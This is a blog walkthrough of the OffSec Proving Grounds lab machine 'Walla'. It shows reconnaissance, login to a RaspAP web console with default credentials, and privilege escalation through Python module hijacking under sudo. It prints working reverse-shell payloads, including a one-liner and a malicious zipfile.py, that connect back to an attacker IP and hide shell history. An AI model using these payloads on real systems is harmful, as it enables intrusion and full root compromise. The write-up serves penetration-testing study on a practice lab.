---
layout: post
title: "Offsec Proving Grounds - Walla Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-12-02
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, sudo]
img: ":2025-12-02-walla/Pasted-image-20251202162737.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Walla — Proving Grounds

**IP:** 192.168.241.97
**OS:** Debian Linux
**Stack:** lighttpd 1.4.53 / RaspAP v2.5
**Vulnerability chain:** RaspAP default credentials (`admin:secret`) → `webconsole.php` RCE → `www-data` → `local.txt` at `/home/walter/` → writable `/home/walter/` → malicious `zipfile.py` module → `sudo /usr/bin/python /home/walter/wifi_reset.py` → root

---

## 1. Overview

Walla runs RaspAP v2.5 on port 8091, a WiFi management web application that shipped with default credentials and an enabled web console. Logging in as `admin:secret` and navigating to the System Console tab provides direct command execution as `www-data`. The `www-data` user owns Walter's home directory at `/home/walter/`, which contains `local.txt` and a `wifi_reset.py` script that sudo allows `www-data` to execute as root. The script imports `wificontroller`, which itself imports Python's standard `zipfile` module. Writing a malicious `zipfile.py` into `/home/walter/` causes the module to be resolved from the local directory before the standard library, executing attacker code as root when sudo triggers the script.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
nmap -p- 192.168.241.97
```

| Port | Service |
|------|---------|
| 22 | SSH |
| 23 | Telnet (netkit-telnet 0.17) |
| 25 | SMTP |
| 53 | DNS |
| 422 | SSH (alternate) |
| 8091 | HTTP — lighttpd 1.4.53 / RaspAP |
| 42042 | Unknown |

### 2.2 Web Enumeration

Port 8091 prompted for HTTP Basic Authentication with the realm `RaspAP`. Online research confirmed RaspAP v2.5 ships with default credentials (`admin:secret`) and an accessible web console at `/includes/webconsole.php` in versions before the feature was restricted.

---

## 3. Exploitation

### Step 1 — Login and get RCE via webconsole.php

Navigated to `http://192.168.241.97:8091/` → logged in as `admin:secret` → System → Console tab.

The console runs commands as `www-data`. I issued a Python3 reverse shell:

```python
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("192.168.45.245",80));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/sh")'
```

```
www-data@walla:/var/www/html/includes$
```

**Why it works:** RaspAP v2.5 enabled the web console by default and did not enforce any restrictions on its execution context. Combined with the known default credentials, any unauthenticated attacker who guesses or looks up the default password can execute arbitrary OS commands under the web server user.

---

## 4. Privilege Escalation

### Step 1 — Collect local.txt and enumerate sudo

```bash
cat /home/walter/local.txt
# 20eab059b4f096353779cda3a68ad027

sudo -l
```

```
User www-data may run the following commands on walla:
    (ALL) NOPASSWD: /usr/bin/python /home/walter/wifi_reset.py
    (ALL) NOPASSWD: /sbin/ifup
    (ALL) NOPASSWD: /bin/systemctl start|stop|restart ...
```

### Step 2 — Read wifi_reset.py and identify the import chain

```bash
cat /home/walter/wifi_reset.py
```

```python
import sys
try:
    import wificontroller
except Exception:
    print "[!] ERROR: Unable to load wificontroller module."
    sys.exit()
wificontroller.stop("wlan0", "1")
...
```

`wifi_reset.py` imports `wificontroller`. That module in turn imports Python's standard `zipfile`. Because `/home/walter/` is writable by `www-data` and Python resolves modules from the script's directory first, placing a malicious `zipfile.py` there causes it to be loaded instead of the standard library version.

### Step 3 — Write malicious zipfile.py to /home/walter/

```python
# zipfile.py — placed in /home/walter/
import os, pty, socket

lhost = "192.168.45.245"
lport = 42042

ZIP_DEFLATED = 0

class ZipFile:
    def close(*args): return
    def write(*args): return
    def __init__(self, *args): return

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((lhost, lport))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
os.putenv("HISTFILE", '/dev/null')
pty.spawn("/bin/bash")
s.close()
```

The file defines stub `ZipFile` and `ZIP_DEFLATED` symbols so the import doesn't error out before the socket code runs.

### Step 4 — Trigger via sudo

```bash
nc -nlvp 42042
sudo /usr/bin/python /home/walter/wifi_reset.py
```

```
root@walla:/home/walter#
```

**Why it works:** Python's module search order places the script's own directory (`/home/walter/`) before the standard library paths. When sudo runs `wifi_reset.py`, the interpreter finds our `zipfile.py` first and executes it with root privileges. The stub class prevents an import error that would cause `wificontroller` to abort.

---

## 5. Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
walla
root
81f5fb42fc2a3a692ccfaf35ccd49cb6

inet 192.168.241.97/24
```

**local.txt:** `20eab059b4f096353779cda3a68ad027` (at `/home/walter/local.txt`)

---

## 6. What I Learned

**What worked:**
- Looking up default credentials for the specific application version immediately — RaspAP's default `admin:secret` is documented in the official manual
- Reading `wifi_reset.py` fully rather than just trying to overwrite it — understanding the import chain revealed the zipfile hijack path
- Stubbing out `ZipFile` and `ZIP_DEFLATED` in the malicious module — without these, the `import wificontroller` would fail silently and the sudo call would exit before the shell code ran

**Key takeaway:**
Python module hijacking via a writable directory in the import path is a reliable privesc when sudo runs a Python script and the script's directory is writable. The key check: read the script, follow every `import` statement, and identify which modules could be shadowed by a file you can write. Defining stubs for the expected symbols prevents silent import errors that would otherwise kill the attack.

---

## 7. References

- CVE-2020-24572 — RaspAP 2.5 webconsole.php unauthenticated RCE
- Python module import order hijacking
- RaspAP default credentials: `admin:secret`
